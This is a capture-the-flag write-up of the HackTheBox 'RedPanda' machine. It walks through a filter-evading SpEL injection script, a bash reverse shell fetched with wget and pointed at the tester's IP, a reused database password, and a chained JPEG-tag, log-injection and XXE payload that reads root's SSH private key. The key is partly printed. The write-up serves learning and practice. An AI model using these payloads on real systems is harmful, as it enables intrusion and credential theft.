# <div align="center">[RedPanda - HackTheBox writeup](https://app.hackthebox.com/machines/RedPanda)</div>

<div align="center">Finding a Spring Boot search box vulnerable to SpEL template injection for a foothold, reusing a database password from the app source to SSH, then chaining a crafted JPEG Artist tag with an XXE payload through a root log parser to read root's SSH key.</div>

<div align="center"> <img alt="Difficulty: Easy" src="https://img.shields.io/badge/Difficulty-Easy-brightgreen" /> <img alt="OS: Linux" src="https://img.shields.io/badge/OS-Linux-blue" /> </div>

<p align="center"><img src="images/01-banner.png" alt="RedPanda" width="300" /></p>

## Introduction

**RedPanda** is an Easy Linux machine built around a **Spring Boot** search application. I found a **server-side template injection** in the search box that let me run commands as the `woodenk` user, recovered a database password from the application source and reused it over SSH, then abused a root-run Java **log parser** with a crafted JPEG and an **XXE** payload to read root's private key.

## Enumeration

I started with a service scan.

```
nmap -sC -sV -oA nmap/redpanda 10.10.11.170
```

```
PORT     STATE SERVICE VERSION
22/tcp   open  ssh     OpenSSH
8080/tcp open  http    Node.js Express framework
```

Port 8080 serves the web app. I fingerprinted it with whatweb.

```
whatweb 10.10.11.170:8080
```

```
Title[Red Panda Search | Made with Spring Boot]
```

The title tells me two useful things: it is a Spring Boot (Java) app, and it has a search feature. Java template engines are a classic place to look for **server-side template injection**, so that is where I started.

## Foothold - Spring Boot SSTI

The home page has a search box that reflects whatever I type back into the page ("You searched for: ..."). I tried a template probe and saw that some characters are filtered. Looking at the behaviour, the usual `${7*7}` expression is blocked because `$` is banned, but Spring's SpEL also accepts the `*{...}` form.

I later found the exact filter in the app source, which rejects these characters:

```java
public String filter(String arg) {
    String[] no_no_words = {"%", "_","$", "~", };
    for (String word : no_no_words) {
        if(arg.contains(word)){
            return "Error occured: banned characters";
        }
    }
    return arg;
}
```

Since `$` is off the table, I built my payload with `*{...}` and avoided the banned characters entirely by passing my command as a sequence of character codes and concatenating them inside the expression. I wrote a small script to do the encoding and give me an interactive prompt.

```python
#!/usr/bin/python3
import requests
from cmd import Cmd
from bs4 import BeautifulSoup

class RCE(Cmd):
    prompt = "$ "
    def decimal(self, args):
        command = args
        commands = []
        for i in command:
            commands.append(str(ord(i)))
        payload = "*{T(org.apache.commons.io.IOUtils).toString(T(java.lang.Runtime).getRuntime().exec(T(java.lang.Character).toString(%s)" % commands[0]
        for i in commands[1:]:
            payload += ".concat(T(java.lang.Character).toString({}))".format(i)
        payload += ").getInputStream())}"
        data = { "name": payload }
        request = requests.post("http://10.10.11.170:8080/search", data=data)
        parser = BeautifulSoup(request.content, 'html.parser')
        result = parser.find_all("h2")[0].get_text().replace('You searched for:','').strip()
        print(result)

    def default(self, args):
        try:
            self.decimal(args)
        except:
            print("%s: command not found" % (args))

RCE().cmdloop()
```

Running it gave me command execution as `woodenk`.

```
python3 exploit.py
$ id
uid=1000(woodenk) gid=1001(logs) groups=1001(logs),1000(woodenk)
```

The user flag was readable straight away.

```
$ cat /home/woodenk/user.txt
<user flag>
```

## A Stable Shell

The template-injection prompt runs one command per request, which is awkward, so I traded it for a proper reverse shell. I hosted a one-line bash shell and had the target pull and run it.

```
cat shell.sh
bash -c 'bash -i >& /dev/tcp/10.10.16.12/1234 0>&1'
```

On my box I served the file and started a listener.

```
python3 -m http.server 80
nc -lvnp 1234
```

Then through the SSTI prompt I fetched and ran it.

```
wget 10.10.16.12/shell.sh
bash shell.sh
```

```
woodenk@redpanda:~$
```

With a real shell I looked at the application source, where I found hardcoded MySQL credentials in the main controller.

```
cat /opt/panda_search/src/main/java/com/panda_search/htb/panda_search/MainController.java
```

```java
conn = DriverManager.getConnection("jdbc:mysql://localhost:3306/red_panda", "woodenk", "RedPandazRule");
```

The password `RedPandazRule` was reused for woodenk's SSH account, so I logged in cleanly.

```
ssh woodenk@10.10.11.170
# password: RedPandazRule
woodenk@redpanda:~$
```

## Understanding the Root Process

To find a privilege escalation path I watched running processes with pspy.

```
./pspy64
```

```
CMD: UID=0  PID=22536 | /bin/sh -c sudo -u woodenk /opt/cleanup.sh
CMD: UID=0  ...        | java -jar /opt/credit-score/...   (log parser, runs as root)
```

Two things stood out. A cleanup job wipes `*.xml` and `*.jpg` files under `/var/tmp` and `/home/woodenk`, and a Java log parser runs as root. The file types being deleted were a strong hint that the parser processes JPEGs and XML, so I read its source.

```
cat /opt/credit-score/LogParser/final/src/main/java/com/logparser/App.java
```

The important parts: it reads each line of `/opt/panda_search/redpanda.log`, splits it on `||` into status, IP, user-agent and URI, loads the JPEG named by the URI, reads its `Artist` EXIF tag, and then opens and updates the XML file at `/credits/<Artist>_creds.xml`.

```java
public static Map parseLog(String line) {
    String[] strings = line.split("\\|\\|");
    ...
    map.put("uri", strings[3]);
    return map;
}

public static String getArtist(String uri) ... {
    String fullpath = "/opt/panda_search/src/main/resources/static" + uri;
    File jpgFile = new File(fullpath);
    Metadata metadata = JpegMetadataReader.readMetadata(jpgFile);
    ... // returns the "Artist" tag
}
```

The log line is attacker-influenced (the user-agent and URI come from my own requests), the `Artist` tag comes from a file I can plant, and the XML path is built by string concatenation with no sanitisation. That gives me three points of control I can chain, and the XML is parsed by `SAXBuilder` with external entities allowed, which means **XXE**.

## Privilege Escalation

The plan: plant a JPEG whose `Artist` tag path-traverses to an XML file I control, make that XML carry an XXE entity that reads root's private key, then inject a log line so the root parser walks the whole chain and writes the key into a file I can read.

First I grabbed a real image and rewrote its `Artist` tag to point at my XML path (relative to `/credits/`).

```
wget http://10.10.11.170:8080/img/greg.jpg
exiftool -Artist="../home/woodenk/privesc" greg.jpg
```

Then I wrote the malicious XML with an XXE entity for root's SSH key. The URI uses traversal so the parser can resolve my JPEG by absolute-ish path.

```xml
<?xml version="1.0" ?>
<!DOCTYPE replace [<!ENTITY key SYSTEM "file:///root/.ssh/id_rsa"> ]>
<credits>
  <author>woodenk</author>
  <image>
    <uri>/../../../../../../../home/woodenk/greg.jpg</uri>
    <privesc>&key;</privesc>
    <views>0</views>
  </image>
  <totalviews>0</totalviews>
</credits>
```

I dropped both files into woodenk's home.

```
cp greg.jpg privesc_creds.xml /home/woodenk
```

Now the trigger. I sent a request whose user-agent injects a `||`-delimited log line pointing the parser at my JPEG. When the root parser next runs, it reads my JPEG, follows the `Artist` tag to `/credits/../home/woodenk/privesc_creds.xml`, resolves the XXE entity, and writes root's key into the `privesc` element.

```
curl http://10.10.11.170:8080 -H "User-Agent: ||/../../../../../../../home/woodenk/greg.jpg"
```

A few moments later, root's private key was sitting in my XML file.

```
cat /home/woodenk/privesc_creds.xml
```

```
<privesc>
-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEAAAAABG5vbmUAAAAEbm9uZQAAAAAAAAABAAAAMwAAAAtzc2gtZW
QyNTUxOQAAACDeUNPNcNZoi+AcjZMtNbccSUcDUZ0OtGk+eas+bFezfQAAAJBRbb26UW29
...
RwNRnQ60aT55qz5sV7N9AAAADXJvb3RAcmVkcGFuZGE=
-----END OPENSSH PRIVATE KEY-----
</privesc>
```

I saved the key, fixed its permissions, and logged in as root.

```
vi id_rsa
chmod 600 id_rsa
ssh root@10.10.11.170 -i id_rsa
```

```
root@redpanda:~#
cat /root/root.txt
<root flag>
```

Rooted.
